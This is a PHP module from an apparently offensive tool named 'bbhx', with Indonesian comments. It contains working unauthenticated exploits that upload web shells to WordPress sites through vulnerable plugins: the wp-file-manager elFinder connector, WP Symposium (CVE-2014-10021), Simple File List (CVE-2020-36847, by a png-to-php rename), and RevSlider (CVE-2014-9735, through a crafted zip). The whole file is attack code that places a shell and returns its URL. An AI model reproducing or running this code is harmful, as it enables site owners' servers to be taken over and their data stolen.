<?php
/**
 * bbhx — mod-basic
 * modul unauth: wp-file-manager (elFinder), wp-symposium, simple-file-list, revslider
 *
 * Pecahan dari bbhx.php (monolith). Di-require oleh bbhx.php.
 */

// ------------------------------------------------------------------ strategi 1: elFinder (unauth)
/** upload shell ke elFinder; return URL absolut atau null */
function try_elfinder(Http $h, $uploadsUrl, $shellName) {
    $connector = $h->u('/wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php');
    $r = $h->request($connector . '?elFinder=1', http_build_query(['cmd' => 'open', 'target' => '', 'init' => '1']), null, ['Content-Type: application/x-www-form-urlencoded']);
    if ($r['code'] !== 200) return null;
    $j = json_decode($r['body'], true);
    if (!is_array($j) || isset($j['error'])) return null;

    // volume root dari response open: cwd.hash (mis. l1_Lw), cwd.url -> .../lib/php/../files/
    $cwd = $j['cwd'] ?? [];
    $rootHash = $cwd['hash'] ?? '';
    $rootUrl  = $cwd['url'] ?? ($j['options']['url'] ?? '');
    if ($rootHash === '') return null;
    $baseUrl = $rootUrl !== '' ? rtrim($h->abs($rootUrl), '/') . '/' : rtrim($uploadsUrl, '/') . '/';
    dbg("elfinder: root hash=$rootHash url=$baseUrl");

    $upload = function ($target) use ($h, $connector, $shellName) {
        $files = [
            'upload[]' => new CURLFile(local_shell_file(), 'application/x-php', $shellName),
            'target'   => $target,
            'cmd'      => 'upload',
        ];
        $up = $h->request($connector . '?elFinder=1', null, $files);
        $uj = json_decode((string) $up['body'], true);
        if (!is_array($uj)) { dbg('elfinder upload: respons bukan JSON (code ' . $up['code'] . ')'); return null; }
        if (!empty($uj['error'])) dbg('elfinder upload error: ' . json_encode($uj['error']));
        foreach (['added', 'uploaded'] as $k) {
            if (!empty($uj[$k][0]['url'])) return $h->abs($uj[$k][0]['url']);
        }
        return null;
    };

    // 1) upload langsung ke root volume (wp-file-manager <= 6.x: wp-content/plugins/wp-file-manager/lib/files/)
    $url = $upload($rootHash);
    if ($url) return $url;

    // 2) fallback: bikin subfolder bbhx lalu upload ke situ
    $mk = $h->request($connector . '?elFinder=1', http_build_query(['cmd' => 'mkdir', 'name' => 'bbhx', 'target' => $rootHash]), null, ['Content-Type: application/x-www-form-urlencoded']);
    $mj = json_decode((string) $mk['body'], true);
    $newHash = $mj['added'][0]['hash'] ?? '';
    if ($newHash !== '') {
        $url = $upload($newHash);
        if ($url) return $url;
        if (!empty($mj['added'][0]['url'])) return $h->abs($mj['added'][0]['url']) . rawurlencode($shellName);
    }
    return null;
}

// ------------------------------------------------------------------ strategi unauth tambahan

/**
 * Kandidat URL shell wp-symposium: upload_dir `./<rand>/` relatif ikut cwd PHP — gak selalu folder script.
 * Urutan: folder script (server/php), root WP (base), root host + ancestor base (WP di subdir, cwd = public_html),
 * wp-admin, wp-content, plugins, folder plugin, server, uploads.
 */
function wps_candidates(Http $h, $dirUrl, $rand, $shellName) {
    $rel = $rand . '/' . $shellName;
    $c = [
        $dirUrl . $rel,
        $h->u('/' . $rel),
    ];
    $origin = preg_replace('#^(https?://[^/]+).*$#i', '$1', $h->base);
    $basePath = trim((string) parse_url($h->base, PHP_URL_PATH), '/');
    if ($origin !== '' && $basePath !== '') {
        $seg = explode('/', $basePath);
        while ($seg) {
            array_pop($seg);
            $c[] = $origin . ($seg ? '/' . implode('/', $seg) : '') . '/' . $rel;
        }
    }
    $c[] = $h->u('/wp-admin/' . $rel);
    $c[] = $h->u('/wp-content/' . $rel);
    $c[] = $h->u('/wp-content/plugins/' . $rel);
    $c[] = $h->u('/wp-content/plugins/wp-symposium/' . $rel);
    $c[] = $h->u('/wp-content/plugins/wp-symposium/server/' . $rel);
    $c[] = $h->u('/wp-content/uploads/' . $rel);
    return array_values(array_unique($c));
}

/** upload shell via WP Symposium <= 14.11 (CVE-2014-10021): UploadHandler tanpa validasi ekstensi */
function try_wpsymposium(Http $h, $shellName) {
    $rand = 'bbhx' . bin2hex(random_bytes(5));
    $eps = [
        '/wp-content/plugins/wp-symposium/server/php/index.php',
        '/wp-content/plugins/wp-symposium/mobile-files/server/php/index.php',
    ];
    foreach ($eps as $ep) {
        $epUrl = $h->u($ep);
        $dirUrl = substr($epUrl, 0, strrpos($epUrl, '/') + 1);
        $r = $h->request($epUrl, null, [
            'uploader_uid' => '1',
            'uploader_dir' => './' . $rand . '/', // wajib folder random baru: folder existing dihapus dulu oleh handler
            'uploader_url' => $dirUrl,
            'files[]'      => new CURLFile(local_shell_file(), 'application/x-php', $shellName),
        ]);
        if ($r['code'] !== 200) { dbg("wp-symposium $ep: code " . $r['code']); continue; }
        // Response JSON handler: files[0] = {name, size, type, error?, url?}. `url` cuma tebakan handler
        // (upload_url yang kita kirim + nama file) — bukan bukti file beneran ada / bisa dieksekusi.
        $j = json_decode((string) $r['body'], true);
        $f0 = (is_array($j) && isset($j['files'][0]) && is_array($j['files'][0])) ? $j['files'][0] : null;
        $upErr = ($f0 && !empty($f0['error'])) ? (string) $f0['error'] : '';
        $cands = [];
        if ($f0 && !empty($f0['url']) && preg_match('#^https?://#i', (string) $f0['url'])) $cands[] = (string) $f0['url'];
        foreach (wps_candidates($h, $dirUrl, $rand, $shellName) as $u) $cands[] = $u;
        $cands = array_values(array_unique($cands));
        foreach ($cands as $u) {
            if (verify_shell($h, $u)) return $u;
        }
        dbg('wp-symposium ' . $ep . ': upload tidak terverifikasi (handler ' . ($upErr !== '' ? 'error: ' . $upErr : 'ok') . '; ' . count($cands) . ' kandidat; body ' . substr(strip_tags((string) $r['body']), 0, 160) . ')');
    }
    return null;
}

/** upload shell via Simple File List <= 4.2.2 (CVE-2020-36847): .png lolos whitelist -> rename ke .php */
function try_simplefilelist(Http $h) {
    $name = 'bbhx' . bin2hex(random_bytes(5));
    $dir = '/wp-content/uploads/simple-file-list/'; // default plugin (bisa beda kalau admin ganti setting)
    $now = (string) time();
    $up = $h->request($h->u('/wp-content/plugins/simple-file-list/ee-upload-engine.php'), null, [
        'eeSFL_ID'            => '1',
        'eeSFL_FileUploadDir' => $dir,
        'eeSFL_Timestamp'     => $now,
        'eeSFL_Token'         => md5('unique_salt' . $now),
        'file'                => new CURLFile(local_shell_file(), 'image/png', $name . '.png'),
    ]);
    if ($up['code'] !== 200 || !has($up['body'], 'SUCCESS')) {
        dbg('simple-file-list upload: code ' . $up['code'] . ' body ' . substr(strip_tags($up['body']), 0, 140));
        return null;
    }
    $rn = $h->request($h->u('/wp-content/plugins/simple-file-list/ee-file-engine.php'), http_build_query([
        'eeSFL_ID'     => '1',
        'eeFileOld'    => $name . '.png',
        'eeListFolder' => '/',
        'eeFileAction' => 'Rename|' . $name . '.php',
    ]));
    if ($rn['code'] !== 200 || !has($rn['body'], 'SUCCESS')) {
        dbg('simple-file-list rename: code ' . $rn['code'] . ' body ' . substr(strip_tags($rn['body']), 0, 140));
        return null;
    }
    return $h->u($dir . $name . '.php');
}

/** zip utk revslider update_plugin: cuma revslider/<shell> (tanpa revslider.php biar plugin asli gak ketimpa) */
function revslider_zip_file($shellName) {
    $zipPath = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_revslider.zip';
    $ok = zip_store_manual($zipPath, [['revslider/' . $shellName, shell_code()]]);
    return $ok ? $zipPath : null;
}

/** upload shell via RevSlider <= 3.0.95 (CVE-2014-9735): admin-ajax update_plugin tanpa auth */
function try_revslider(Http $h, $shellName) {
    $zip = revslider_zip_file($shellName);
    if (!$zip) return null;
    $r = $h->request($h->u('/wp-admin/admin-ajax.php'), null, [
        'action'        => 'revslider_ajax_action',
        'client_action' => 'update_plugin',
        'update_file'   => new CURLFile($zip, 'application/zip', 'revslider.zip'),
    ]);
    // sukses: body memuat "Update in progress" (walau abis itu error "Wrong update extracted folder", zip sudah terlanjur diekstrak)
    if ($r['code'] !== 200 || !has($r['body'], 'Update in progress')) {
        dbg('revslider: code ' . $r['code'] . ' body ' . substr(strip_tags($r['body']), 0, 140));
        return null;
    }
    return $h->u('/wp-content/plugins/revslider/temp/update_extract/revslider/' . $shellName);
}


